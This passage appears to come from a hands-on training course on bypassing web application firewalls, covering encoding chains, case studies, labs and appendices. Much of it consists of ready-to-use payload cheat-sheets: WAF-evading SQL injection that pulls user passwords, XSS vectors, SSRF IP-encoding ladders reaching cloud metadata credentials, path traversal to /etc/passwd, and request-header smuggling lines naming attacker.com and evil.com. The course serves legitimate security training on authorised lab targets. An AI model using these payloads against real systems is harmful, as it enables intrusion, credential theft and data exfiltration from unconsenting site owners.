| Double URL `%25XX` | WAF decodes once → sees literal `%XX` | App decodes twice |
| Unicode best-fit | WAF sees raw `\uFF1C` | Browser maps to ASCII `<` |
| NFKC normalization | WAF sees full-width chars | `unicodedata.normalize('NFKC')` collapses to ASCII |
| HTML entities | WAF sees `&#97;` | Browser HTML-decodes to `a` |
| Versioned SQL comment | WAF regex `/UNION/` misses `/*!50000UNION*/` | MySQL executes if version ≥ 5.0 |
| JSON-in-SQL | WAF grammar lacks JSON ops | DB has native JSON operators |
| Overlong UTF-8 `%c0%af` | WAF doesn't decode invalid sequences | Some FS layers accept |

> 💡 The real question is never "what encodings exist". It's **"where does each component in the chain decode?"** Trace the pipeline.

### 4.1.4 NFKC normalization — Jorge Lajara's pattern

```python
import unicodedata
unicodedata.normalize('NFKC', '＜img src=p onerror=prompt(1)＞')
# → '<img src=p onerror=prompt(1)>'
```

Any backend calling `normalize('NFKC')` (or `'NFKD'`) on input **after** WAF inspection is vulnerable.

**Replacement table (selected; full table in Appendix A):**

| Target | Full-width | Math / other |
|---|---|---|
| `<` | `＜` U+FF1C | `〈` U+3008 |
| `>` | `＞` U+FF1E | `〉` U+3009 |
| `'` | `＇` U+FF07 | `ˈ` U+02C8 |
| `(` | `（` U+FF08 | `⁽` U+207D |
| `=` | `＝` U+FF1D | `⁼` U+207C |
| `script` | `ｓｃｒｉｐｔ` | `𝓼𝓬𝓻𝓲𝓹𝓽`, `scrıpt` (ı = U+0131) |

### 4.1.5 Chaining strategy

```mermaid
flowchart TB
  ONE[1 layer] --> S1{blocked?}
  S1 -->|no| WIN1[✅]
  S1 -->|yes| TWO[2 layers — DIFFERENT family]
  TWO --> S2{blocked?}
  S2 -->|no| WIN2[✅]
  S2 -->|yes| THREE[3 layers — DIFFERENT family]
```

> ⚠️ **Common mistake:** stacking the *same* encoding (triple URL, etc.) instead of switching families. Each layer must be decoded by a *different* parser in the chain.

🪙 The most reliable chains combine **one encoding the WAF doesn't decode** with **one encoding the target context decodes**. NFKC (WAF blind) + JS event handler (browser decoded) is the canonical pair.

### 4.1.6 SSRF IP-encoding cheat-sheet

```
127.0.0.1                            canonical
127.1                                short form
[::]                                 IPv6 all-zeros
[0:0:0:0:0:ffff:127.0.0.1]           IPv6-mapped IPv4
2130706433                           dword decimal
017700000001                         octal
0x7f000001                           hex
0x7f.1                               mixed
127.0.0.1.nip.io                     DNS rebind
http://127.0.0.1#@evil.com/          fragment confusion
http://attacker:80@127.0.0.1/        userinfo confusion
```

### 4.1.7 Path-traversal chains

| Encoding | Bypass when |
|---|---|
| `../` | naïve filter |
| `..%2f` | URL-encoded, single-decode |
| `..%252f` | double URL — single-pass decoder |
| `..;/` | Java / Tomcat parameter delimiter |
| `..%c0%af` | overlong UTF-8 (classic IIS) |
| `..%u002f` | `%u` Unicode (legacy IIS) |
| `....//` | naive `..` stripping |
| `%2e%2e\` | Windows backslash |

## 🔬 4.2 Cases (6 min)

### Case 1 — XSS via NFKC normalisation (Jorge Lajara, canonical)

WAF blocks `<img src=p onerror=prompt(1)>`. Attacker sends `＜img src⁼p onerror⁼＇prompt⁽1⁾＇﹥`. Flask backend with `unicodedata.normalize('NFKC', request.args.get(...))` collapses it back to executable HTML.

### Case 2 — Akamai 30-XSS chain (@nagashy)

`co\u006efirm(domain)` and `onc\u006Cick=…`. The JSON parser decodes `\u006e` → `n` *after* WAF inspection. **30 chained XSS findings on one bug-bounty program.**

### Case 3 — Multi-layer SSRF

| # | Payload | Result |
|---|---|---|
| 1 | `127.0.0.1` | blocked |
| 2 | `localhost` | blocked |
| 3 | `[0:0:0:0:0:ffff:127.0.0.1]` | blocked (regex added) |
| 4 | `0x7f.1` | ✅ |
| 5 | reach AWS IMDS via `0xa9.0xfe.0xa9.0xfe/latest/meta-data/iam/security-credentials/` | ✅ creds |

### Case 4 — JSON + versioned-comment SQLi chain

```sql
1' /*!50000UNI*/ON /*!50000SEL*//*comment*/ECT (json_object('p',(SELECT pass FROM users)))-- -
```
Beats Cloudflare and Akamai signature WAFs simultaneously.

### Case 5 — Double URL path traversal

```http
GET /static/..%252f..%252f..%252fetc%252fpasswd HTTP/1.1
```

Front-end nginx decodes once → `/static/..%2f..%2f..%2fetc%2fpasswd` (still benign-looking). Apache backend decodes again → `/static/../../../etc/passwd`.

### Case 6 — XML / SOAP CDATA chunking

```xml
<!-- WAF blocks SELECT, UNION -->
<query><![CDATA[SEL]]><![CDATA[ECT * FROM users]]></query>
<!-- after XML parser concat: SELECT * FROM users -->
```

## 🎯 4.3 Hands-on Lab — Dojo (7 min)

### Lab 4.1 — Re-solve Encoding with **chains**

🔗 https://dojo-yeswehack.com/challenge/play/2bd9b12a-bf98-4252-82e9-9d6156a2c6c8

Now chain multiple layers:

| # | Payload | Layers stacked |
|---|---|---|
| 1 | `<img src=x onerror=alert(1)>` | none — baseline blocked |
| 2 | `<img src=x onerror=&#97;lert(1)>` | HTML entity on `a` |
| 3 | `<img src=x onerror=&#x61;lert%281%29>` | HTML entity + URL |
| 4 | `＜img src=x onerror=alert(1)＞` | NFKC full-width brackets |
| 5 | `＜img src=x onerror=&#x61;lert%281%29＞` | NFKC + entity + URL — **three layers** |

For each success, check **waf** to confirm no `<img` match, and **code** to confirm browser-side restoration.

### Lab 4.2 — SSRF + IP encoding ladder

📚 https://dojo-yeswehack.com/learn/vulnerabilities/ssrf

Apply in order until one wins:
1. `127.1` → 2. `2130706433` → 3. `0x7f000001` → 4. `0x7f.1` → 5. `[::ffff:127.0.0.1]` → 6. `127.0.0.1.nip.io`

### Lab 4.3 — XSS + Unicode normalisation

📚 https://dojo-yeswehack.com/learn/vulnerabilities/xss

On a Python/Flask challenge, try full-width `＜＞` and mathematical `⁼`. Confirm via **inspect** for `unicodedata.normalize(...)`.

### Lab 4.4 — XXE + CDATA chunking

📚 https://dojo-yeswehack.com/learn/vulnerabilities/xxe

Split `<!ENTITY` declarations across CDATA boundaries — many XML parsers concatenate CDATA at parse time → reassembled entity declaration fires.

### Module 4 — exam questions

1. Why does NFKC normalization enable XSS that NFC does not?
2. Construct an SSRF combining IP encoding **and** a 30x open-redirect.
3. Difference between `%c0%af` and `%2f` from a parser's perspective?
4. Why is "stack the same encoding more times" worse than "switch encoding families"?

---

# Appendices

## Appendix A — Payload cheat-sheets

### A.1 SQLi — WAF-evading

```sql
-- Whitespace alternatives
'/**/UNION/**/SELECT/**/1,2,3--
'%09UNION%09SELECT%091,2,3--
'+UNION+SELECT+1,2,3--
'(UNION)(SELECT(1),(2),(3))--

-- MySQL versioned comments
'/*!50000UNION*/(/*!SELECT*/(1),(2),(3))--

-- JSON-in-SQL (Team82)
'|| (SELECT '' FROM users WHERE name=:'admin')::jsonb @> '{}' --

-- Case + filter collision
' UNI"ON SEL"ECT 1,2,3 FR"OM flag --

-- Hex / unicode
' UNION SELECT 0x666c6167 FROM flag--
' \u0055NION SELECT 1 FROM flag--

-- Boolean-blind oracles
' AND IF((SELECT SUBSTR(flag,1,1) FROM flag)='a',SLEEP(2),0)--
' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(2) ELSE pg_sleep(0) END)--

-- Stacked queries
'; SELECT pg_sleep(5)--
'; WAITFOR DELAY '0:0:5'--
```

### A.2 XSS — WAF-evading

```html
<!-- Tag obfuscation -->
<svg/onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<marquee onstart=alert(1)>

<!-- Event encoding -->
<img src=x onerror=&#97;lert(1)>
<img src=x onerror=&#x61;lert(1)>
<img src=x onerror=alert%281%29>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<img src=x onerror=top['al'+'ert'](1)>

<!-- NFKC normalisation -->
＜img src=x onerror=alert(1)＞
＜script＞alert(1)＜/script＞

<!-- DOM-context -->
"-alert(1)-"
';alert(1);//
javascript:alert(1)
data:text/html,<script>alert(1)</script>

<!-- Mutation XSS -->
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

### A.3 SSRF — IP encoding ladder

```
127.0.0.1
127.1
[::]
[::1]
[0:0:0:0:0:ffff:127.0.0.1]
2130706433
017700000001
0x7f000001
0x7f.1
127.0.0.1.nip.io
http://127.0.0.1#@evil.com/
http://attacker:80@127.0.0.1/
```

### A.4 Path traversal

```
../etc/passwd
..%2fetc%2fpasswd
..%252fetc%252fpasswd
%2e%2e%2fetc%2fpasswd
..;/etc/passwd
..%c0%afetc/passwd
..%u002fetc/passwd
....//etc/passwd
%2e%2e\etc\passwd
```

### A.5 Header smuggling

```
X-Forwarded-Host: attacker.com
X-Forwarded-For: 127.0.0.1
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-HTTP-Method-Override: PUT
Content-Length : 5                       (space before colon)
Transfer-Encoding: chunked, identity
Expect: 100-continue
Expect:
 100-continue                            (obsolete line folding — CVE-2025-32094)
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

### A.6 NFKC normalisation full table

| Target | NFKC sources |
|---|---|
| `<` | `＜` U+FF1C · `〈` U+3008 · `❮` U+276E · `〈` U+2329 |
| `>` | `＞` U+FF1E · `〉` U+3009 · `❯` U+276F · `〉` U+232A |
| `'` | `＇` U+FF07 · `ˈ` U+02C8 · `ʹ` U+02B9 |
| `"` | `＂` U+FF02 · `˝` U+02DD · `〝` U+301D |
| `(` | `（` U+FF08 · `⁽` U+207D · `₍` U+208D · `❨` U+2768 |
| `)` | `）` U+FF09 · `⁾` U+207E · `₎` U+208E · `❩` U+2769 |
| `=` | `＝` U+FF1D · `⁼` U+207C · `₌` U+208C |
| `/` | `／` U+FF0F · `⁄` U+2044 · `∕` U+2215 |
| `;` | `；` U+FF1B · `⁏` U+204F |
| `:` | `：` U+FF1A · `︓` U+FE13 |
| ` ` | `␣` U+2423 · `　` U+3000 · `⠀` U+2800 |

## Appendix B — Burp Suite workflow per technique

> ⚠️ Authorised targets only.

```mermaid
flowchart LR
  RECON[Recon<br/>wafw00f + response headers] --> PROBE[Probe<br/>Param Miner + V/H]
  PROBE --> ID{Primitive?}
  ID -->|Filter Coll.| HACK[Hackvertor]
  ID -->|Transformation| HACK
  ID -->|Exclude Spaces| INT[Intruder Sniper]
  ID -->|Encoding| HACK
  ID -->|Smuggling| SMUG[Smuggler v3<br/>Turbo Intruder]
  ID -->|Header| REP[Repeater manual]
  HACK & INT & SMUG & REP --> EX[Exploit + screenshot]
  EX --> REPORT[Burp Report]
```

| Technique | Burp recipe |
|---|---|
| WAF ID | wafw00f integration; inspect `Server`, `Via`, `CF-Ray`, `X-Akamai-Transformed` |
| Filter Collision | Intruder Sniper character probe; pivot Repeater with the collision payload |
| Transformation | Hackvertor: `<@unicode_escape><@base64>{{7*7}}</@base64></@unicode_escape>` |
| Exclude Spaces | Intruder Sniper on space; payloads: `%09`, `%0b`, `%0c`, `+`, `/**/`, `;`, `()` |
| Encoding | Hackvertor layered: `<@urlencode><@urlencode>../../etc/passwd</@urlencode></@urlencode>` |
| Smuggling detect | HTTP Request Smuggler v3.0 → V/H probe on every endpoint |
| Smuggling exploit | Turbo Intruder `requestsPerConnection=2, pipeline=False` |
| Method confusion | Repeater verb tampering (PUT, DELETE, PROPFIND, custom) |
| Header smuggling | Hackvertor preset header injection list |
| Next.js bypass | Repeater add `x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware` |

## Appendix C — Tool index

| Tool | Layer | Use |
|---|---|---|
| `wafw00f -a` | recon | WAF identification (150+ supported) |
| HTTP Request Smuggler v3.0 (Burp) | smuggling | V/H primitive probes |
| `smuggler.py` (defparam) | smuggling | classic CL/TE detection |
| `h2cSmuggler` (Bishop Fox) | smuggling | h2c upgrade |
| `http-garden` (Narf Industries) | smuggling | differential fuzzer |
| Hackvertor (Burp) | encoding | inline encoding chains |
| Param Miner (Burp) | recon | hidden params/headers |
| Turbo Intruder (Burp) | smuggling | timing-precise sends |
| Nuclei | scan | CVE templates (e.g. CVE-2025-29927) |
| `sqlmap --tamper=` | SQLi | tamper scripts |
| Censys / Shodan / FavFreak | recon | origin discovery |
| `CloakQuest3r` | recon | origin discovery |

## Appendix D — Glossary

| Term | Definition |
|---|---|
| **CRS** | OWASP Core Rule Set (ModSecurity / Coraza) |
| **PL** | Paranoia Level (CRS 1-4) |
| **CL.TE / 0.CL / TE.0** | Smuggling classes — front/back disagreement on length |
| **V/H probe** | Visible/Hidden header probe for parser discrepancy |
| **RQP** | Response Queue Poisoning |
| **h2c** | HTTP/2 cleartext — upgradable from HTTP/1.1 |
| **NFKC** | Unicode normalisation form — combining + compatibility |
| **Funky Chunks** | Chunk-extension parsing primitive (Bonde Weikop, Jun 2025) |
| **MadeYouReset** | HTTP/2 server-initiated reset DDoS (CVE-2025-8671) |
| **Rapid Reset** | HTTP/2 client-initiated reset DDoS (CVE-2023-44487) |
| **Obsolete line folding** | RFC 9112 §5.2 deprecated header continuation; root of CVE-2025-32094 |

## Appendix E — Common mistakes diagnostic

| Symptom | Likely cause | Fix |
|---|---|---|
| Payload "doesn't work", no info | Didn't read **waf** panel | See what bytes WAF actually inspected |
| WAF allowed, no execution | Didn't read **code** panel | Payload reached sink but syntax is wrong |
| Worked once, doesn't repeat | Rate limit / cooldown / cache | Clear cookies, change UA, retry |
| Filter strips characters | Wrong primitive category | Switch from encoding → filter collision |
| 4 encoding layers, still blocked | Stacking same family | Switch family (URL → entity → NFKC) |
| Sink unclear in `inspect` | Look for `eval`, `render_template_string`, raw SQL concat | Those are the sinks |
| 0.CL probe times out | WAF blocks the timeout | Switch to V/H probes (HTTP Request Smuggler v3.0) |

## Appendix F — Dojo challenge index

| # | Challenge | Maps to |
|---|---|---|
| 0 | [Tutorial — PunchStarter](https://dojo-yeswehack.com/challenge/tutorial) | §0 |
| 1 | [WAF Bypass — Filter Collision](https://dojo-yeswehack.com/challenge/play/653999fd-8330-4993-86aa-c18343210a89) | Lab 1.1 |
| 2 | [WAF Bypass — Transformation](https://dojo-yeswehack.com/challenge/play/cf661322-d237-47ad-a8ec-2650aa880b47) | Lab 1.2, 2.1 |
| 3 | [WAF Bypass — Exclude Spaces](https://dojo-yeswehack.com/challenge/play/c3aff530-31c9-469d-86dc-547f6195beef) | Lab 1.3 |
| 4 | [WAF Bypass — Encoding](https://dojo-yeswehack.com/challenge/play/2bd9b12a-bf98-4252-82e9-9d6156a2c6c8) | Lab 1.4, 4.1 |
| 5 | [Unknown Syntax — parse_url](https://dojo-yeswehack.com/challenge/play/dff46b4f-6c70-4067-9540-1a35f74a5eb2) | Lab 3.1 |
| 6 | [Python Pitfalls — urljoin](https://dojo-yeswehack.com/challenge/play/8d7e9b0d-3e0b-4f45-b3b9-679616e10feb) | Lab 3.2 |
| 7 | [SSRF module](https://dojo-yeswehack.com/learn/vulnerabilities/ssrf) | Lab 4.2 |
| 8 | [XSS module](https://dojo-yeswehack.com/learn/vulnerabilities/xss) | Lab 4.3 |
| 9 | [Path Traversal module](https://dojo-yeswehack.com/learn/vulnerabilities/path-traversal) | Lab 3.3 |
| 10 | [XXE module](https://dojo-yeswehack.com/learn/vulnerabilities/xxe) | Lab 4.4 |
| 11 | [Challenge of the Month](https://dojo-yeswehack.com/challenge-of-the-month) | Continuing practice |

## Appendix G — Recommended reading (research only; labs stay on Dojo)

### Primary research — must-read
- James Kettle — *HTTP/1.1 Must Die: The Desync Endgame*, Black Hat USA 2025 / DEF CON 33 — portswigger.net/research/http1-must-die
- Orange Tsai — *Confusion Attacks: Exploiting Hidden Semantic Ambiguity in Apache HTTP Server*, BH USA 2024 — blog.orange.tw
- Siddhant Kalgutkar (Praetorian) — *How I Found the Worst ASP.NET Vulnerability — A $10K Bug (CVE-2025-55315)*
- Tel Aviv U. + Imperva — *MadeYouReset* (CVE-2025-8671), August 2025
- Claroty Team82 / Noam Moshe — *JS-ON: Security-OFF*
- Zafran — *BreakingWAF*
- Jeppe Bonde Weikop — *Funky Chunks*, 18 June 2025
- zhero-web-sec — *Next.js and the corrupt middleware* (CVE-2025-29927)
- Bishop Fox / Jake Miller — *h2c Smuggling*
- Bartek Nowotarski — *HTTP/2 CONTINUATION Flood*
- Brumens — *The Art of Bypassing WAFs*, NahamCon 2024 (origin of the four Dojo primitives)

### Vendor postmortems
- Vercel — Next.js Middleware bypass
- Akamai — CVE-2025-32094 official advisory
- Microsoft MSRC — CVE-2025-55315 advisory
- Cloudflare — internal desync write-ups
- Imperva — MadeYouReset technical analysis

### RFCs
- RFC 9110 — HTTP Semantics
- RFC 9112 — HTTP/1.1 (§5.2 obsolete line folding, §6.1 CL vs TE, §7.1.1 chunk extensions)
- RFC 9113 — HTTP/2
- RFC 3986 — URI generic syntax

---

